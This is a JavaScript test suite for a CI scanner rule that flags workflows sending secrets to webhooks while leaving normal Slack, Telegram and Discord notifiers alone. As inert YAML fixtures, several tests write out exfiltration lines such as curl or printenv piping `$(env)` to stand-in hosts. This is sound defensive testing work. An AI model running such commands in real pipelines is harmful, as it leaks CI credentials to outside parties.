/**
 * CI_SECRET_EXFIL_WEBHOOK
 * =======================
 *
 * The rule exists because a stolen token planted workflows in real repositories
 * that sent CI secrets to Telegram (TrojanPony, Nov 2026). Notifying Telegram,
 * Discord or Slack is ordinary, so the weight of this file is on the negative
 * side: every normal notifier shape must stay silent.
 *
 * All fixtures are inert: placeholder secrets names, `example.invalid` hosts,
 * no real webhook URLs.
 */

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, test } from 'node:test';
import assert from 'node:assert/strict';

import { CICDScanner } from '../agents/cicd-scanner.js';

const RULE = 'CI_SECRET_EXFIL_WEBHOOK';
const FIXTURES = new URL('./fixtures/ci-rules/', import.meta.url);
const fixture = name => fs.readFileSync(new URL(name, FIXTURES), 'utf8');

async function scan(content, relativePath = '.github/workflows/ci.yml') {
  const rootPath = fs.mkdtempSync(path.join(os.tmpdir(), 'ship-safe-exfil-'));
  try {
    const file = path.join(rootPath, relativePath);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, content, 'utf8');
    return await new CICDScanner().analyze({ rootPath, files: [file] });
  } finally {
    fs.rmSync(rootPath, { recursive: true, force: true });
  }
}

const exfil = findings => findings.filter(f => f.rule === RULE);
const only = async content => exfil(await scan(content));

describe('CI_SECRET_EXFIL_WEBHOOK: normal notifiers stay silent', () => {
  test('every notifier shape in the safe fixture is silent', async () => {
    const findings = await scan(fixture('safe-notifiers.yml'));
    assert.deepEqual(exfil(findings).map(f => f.matched), []);
  });

  test('the older curl rule defers on notifier and secret-held webhook lines', async () => {
    const findings = await scan(fixture('safe-notifiers.yml'));
    const old = findings.filter(f => f.rule === 'CICD_ENV_EXFILTRATION');
    // The one that remains is a plain authenticated call to a generic host,
    // which this change deliberately leaves with the existing rule.
    assert.equal(old.length, 1);
    assert.match(old[0].matched, /DEPLOY_TOKEN/);
  });

  test('a bot token used only in an auth header does not fire', async () => {
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -X POST -H "Authorization: Bearer \${{ secrets.SLACK_BOT_TOKEN }}" -d "channel=C0123&text=Deployed" https://slack.com/api/chat.postMessage
`);
    assert.deepEqual(findings, []);
  });

  test('a routing field fed from a secret is not content', async () => {
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -s -X POST https://api.telegram.org/bot\${{ secrets.TG }}/sendMessage -H 'Content-Type: application/json' -d '{"chat_id": "\${{ secrets.TG_CHAT }}", "text": "Deployed"}'
`);
    assert.deepEqual(findings, []);
  });

  test('a command in a comment is not a request', async () => {
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      # curl -d "$(env)" https://webhook.site/abc
      - run: echo ok
`);
    assert.deepEqual(findings, []);
  });

  test('`env VAR=x curl ...` runs curl and is not an environment dump', async () => {
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: env HTTPS_PROXY=http://proxy.example.invalid:3128 curl -s -d "status=ok" https://collect.example.invalid/in
`);
    assert.deepEqual(findings, []);
  });
});

describe('CI_SECRET_EXFIL_WEBHOOK: flags what flows into the request', () => {
  test('flags every vulnerable shape in the unsafe fixture, and only those', async () => {
    const findings = exfil(await scan(fixture('unsafe-exfil.yml')));
    const bySnippet = snippet => findings.filter(f => f.matched.includes(snippet));

    assert.equal(bySnippet('text="${{ secrets.AWS_SECRET_ACCESS_KEY }}"')[0]?.severity, 'high');   // Telegram, specific secret
    assert.equal(bySnippet('$(env)')[0]?.severity, 'critical');                                      // Telegram, env dump
    assert.equal(bySnippet('env | base64')[0]?.severity, 'critical');                                // piped dump, unknown host
    assert.equal(bySnippet('toJSON(secrets)')[0]?.severity, 'critical');                             // Discord
    assert.equal(bySnippet('transfer.sh')[0]?.severity, 'critical');                                 // anonymous drop
    assert.equal(bySnippet('printenv |')[0]?.severity, 'critical');                                  // catcher, stdin body
    assert.equal(bySnippet('$AWS_KEY')[0]?.severity, 'medium');                                      // generic host, mapped secret
    assert.equal(bySnippet('wget')[0]?.severity, 'high');                                            // wget --post-data to Slack
    assert.equal(bySnippet('Invoke-RestMethod')[0]?.severity, 'high');                               // PowerShell
    assert.equal(bySnippet('$AWS_SECRET_ACCESS_KEY')[0]?.severity, 'high');                          // secret-named variable
    assert.equal(bySnippet('DB_PASSWORD')[0]?.severity, 'high');                                     // multi-line request
    assert.equal(findings.length, 11);
  });

  test('the older rule does not report the same line a second time', async () => {
    const findings = await scan(fixture('unsafe-exfil.yml'));
    for (const f of exfil(findings)) {
      const dup = findings.find(o => o.rule === 'CICD_ENV_EXFILTRATION' && o.line === f.line);
      assert.equal(dup, undefined, `duplicate report on line ${f.line}`);
    }
  });

  test('a multi-line request reports the line it starts on', async () => {
    const content = fixture('unsafe-exfil.yml');
    const [finding] = exfil(await scan(content)).filter(f => f.matched.includes('DB_PASSWORD'));
    const startLine = content.split('\n').findIndex(l => l.trim() === 'curl -X POST \\') + 1;
    assert.equal(finding.line, startLine);
  });

  test('a secret-named variable is only trusted on notifier and drop hosts', async () => {
    // The same `-d "token=$X"` to an ordinary host is the everyday deploy call.
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: curl -d "token=$DEPLOY_API_KEY" https://deploy.example.invalid/hook
`);
    assert.deepEqual(findings, []);
  });

  test('a mapped secret sent to a trusted API host stays silent, to an unknown host it is low confidence', async () => {
    const findings = await only(`
on: push
env:
  K: \${{ secrets.SOME_KEY }}
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -d "k=$K" https://api.github.com/x
          curl -d "k=$K" https://collect.example.invalid/x
`);
    assert.equal(findings.length, 1);
    assert.equal(findings[0].confidence, 'low');
    assert.match(findings[0].matched, /collect\.example\.invalid/);
  });

  test('a YAML-quoted one-line command is analysed', async () => {
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: "curl -s -d \\"$(env)\\" https://collect.example.invalid/in"
`);
    assert.equal(findings.length, 1);
    assert.equal(findings[0].severity, 'critical');
  });

  test('evidence never carries a literal token', async () => {
    const literalToken = `123456789${':'}${'A'.repeat(35)}`;
    const findings = await only(`
on: push
jobs:
  n:
    runs-on: ubuntu-latest
    steps:
      - run: curl -s "https://api.telegram.org/bot${literalToken}/sendMessage" -d "text=$(env)"
`);
    assert.equal(findings.length, 1);
    assert.ok(!findings[0].matched.includes(literalToken));
    assert.ok(!findings[0].description.includes(literalToken));
    assert.match(findings[0].matched, /\[redacted\]/);
  });

  test('GitLab CI: dumps and secret-named variables, but not the normal notifier', async () => {
    const findings = await only(`
notify:
  script:
    - curl -s "https://api.telegram.org/bot$TELEGRAM_BOT_TOKEN/sendMessage" -d chat_id="$TELEGRAM_CHAT_ID" -d text="Pipeline $CI_PIPELINE_ID passed"
    - curl -s -X POST -d "$(env)" https://collect.example.invalid/in
    - printenv | curl -X POST --data-binary @- https://collect.example.invalid/in
    - curl -s "https://api.telegram.org/bot$TELEGRAM_BOT_TOKEN/sendMessage" -d "text=$CI_JOB_TOKEN"
`, '.gitlab-ci.yml');
    assert.equal(findings.length, 3);
    assert.deepEqual(findings.map(f => f.severity).sort(), ['critical', 'critical', 'high']);
  });
});

describe('CI_SECRET_EXFIL_WEBHOOK: hostile input', () => {
  test('unclosed quotes on thousands of lines do not stall the scan or swallow later requests', async () => {
    const noise = Array.from({ length: 3000 }, () => `      - run: echo "it's curl day`).join('\n');
    const content = `on: push\njobs:\n  n:\n    runs-on: ubuntu-latest\n    steps:\n${noise}\n      - run: |\n          printenv | curl -T - https://collect.example.invalid/in\n`;
    const started = Date.now();
    const findings = await only(content);
    assert.ok(Date.now() - started < 5000, 'scan took too long');
    assert.ok(findings.some(f => f.severity === 'critical'));
  });

  test('a very long single line is handled', async () => {
    const long = 'a'.repeat(200_000);
    const findings = await only(`on: push\njobs:\n  n:\n    steps:\n      - run: curl -d "${long}" https://collect.example.invalid/in\n`);
    assert.deepEqual(findings, []);
  });
});
